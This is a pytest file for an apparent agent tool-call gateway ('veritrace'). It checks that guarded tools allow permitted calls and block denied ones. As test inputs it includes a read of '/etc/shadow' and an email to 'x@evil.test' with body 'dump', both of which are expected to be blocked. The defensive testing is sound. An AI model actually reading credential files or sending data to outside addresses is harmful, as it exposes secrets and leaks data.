"""Framework hooks: the neutral wrapper (always tested) and the LangChain hook (if installed)."""

from __future__ import annotations

from pathlib import Path

import pytest

from veritrace.auditor import Verifier
from veritrace.gateway.hooks import guard_callable, guard_langchain_tools
from veritrace.gateway.interceptor import Interceptor, ToolBlocked
from veritrace.policy import load_policy_file
from veritrace.record import RecordStore
from veritrace.record.recorder import Recorder

from .conftest import ROOT, World, make_clock

POLICY = load_policy_file(ROOT / "eval" / "demo" / "assistant.policy")


@pytest.fixture
def rig(tmp_path: Path, world: World):  # type: ignore[no-untyped-def]
    store = RecordStore(tmp_path / "h.db")
    recorder = Recorder(store, POLICY, world.enforcer, clock=make_clock())
    yield Interceptor(recorder, world.agent.cert_id), store
    store.close()


def test_guard_callable_runs_allowed_calls_and_blocks_the_rest(rig, world: World) -> None:  # type: ignore[no-untyped-def]
    interceptor, store = rig
    ran: list[str] = []

    def read_file(path: str) -> str:
        ran.append(path)
        return f"contents of {path}"

    guarded = guard_callable(interceptor, "read_file", read_file)
    assert guarded.__name__ == "read_file"
    assert guarded(path="workspace/a.txt") == "contents of workspace/a.txt"
    with pytest.raises(ToolBlocked) as blocked:
        guarded(path="/etc/shadow")
    assert blocked.value.outcome.verdict is not None and ran == ["workspace/a.txt"]
    assert store.count() == 2
    assert Verifier(POLICY, world.trust).verify_all(store).ok


def test_guard_callable_fails_closed_when_enforcement_breaks(rig) -> None:  # type: ignore[no-untyped-def]
    interceptor, store = rig
    ran: list[str] = []
    guarded = guard_callable(interceptor, "read_file", lambda path: ran.append(path))
    store.close()
    with pytest.raises(ToolBlocked):
        guarded(path="workspace/a.txt")
    assert ran == []


def test_guard_callable_rejects_positional_arguments(rig) -> None:  # type: ignore[no-untyped-def]
    interceptor, _ = rig
    guarded = guard_callable(interceptor, "read_file", lambda path: path)
    with pytest.raises(TypeError):
        guarded("workspace/a.txt")  # type: ignore[call-arg]


# ------------------------------------------------------------------------------ LangChain
def test_langchain_tools_are_guarded_and_blocks_reach_the_agent_as_text(rig, world: World) -> None:  # type: ignore[no-untyped-def]
    # langchain-core is deliberately not a dependency (MPL-2.0 transitive packages, D-027), so
    # this test runs only where it is installed. importorskip must be *inside* the test: at module
    # level it would skip the whole file, including the always-on tests above.
    lc = pytest.importorskip("langchain_core.tools", reason="langchain-core is not installed")
    interceptor, store = rig
    executed: list[str] = []

    @lc.tool
    def read_file(path: str) -> str:
        """Read a file."""
        executed.append(path)
        return f"contents of {path}"

    @lc.tool
    def send_email(to: str, body: str) -> str:
        """Send an email."""
        executed.append(f"mail {to}")
        return "sent"

    tools = {t.name: t for t in guard_langchain_tools([read_file, send_email], interceptor)}
    assert set(tools) == {"read_file", "send_email"}
    assert tools["read_file"].description == read_file.description

    assert tools["read_file"].invoke({"path": "customers/a.csv"}) == "contents of customers/a.csv"
    blocked = tools["send_email"].invoke({"to": "x@evil.test", "body": "dump"})
    assert "VeriTrace blocked this call" in blocked and "DENY" in blocked
    assert executed == ["customers/a.csv"]  # the denied email did not execute
    assert tools["send_email"].invoke({"to": "bob@corp.example", "body": "hi"}) == "sent"
    assert store.count() == 3 and Verifier(POLICY, world.trust).verify_all(store).ok
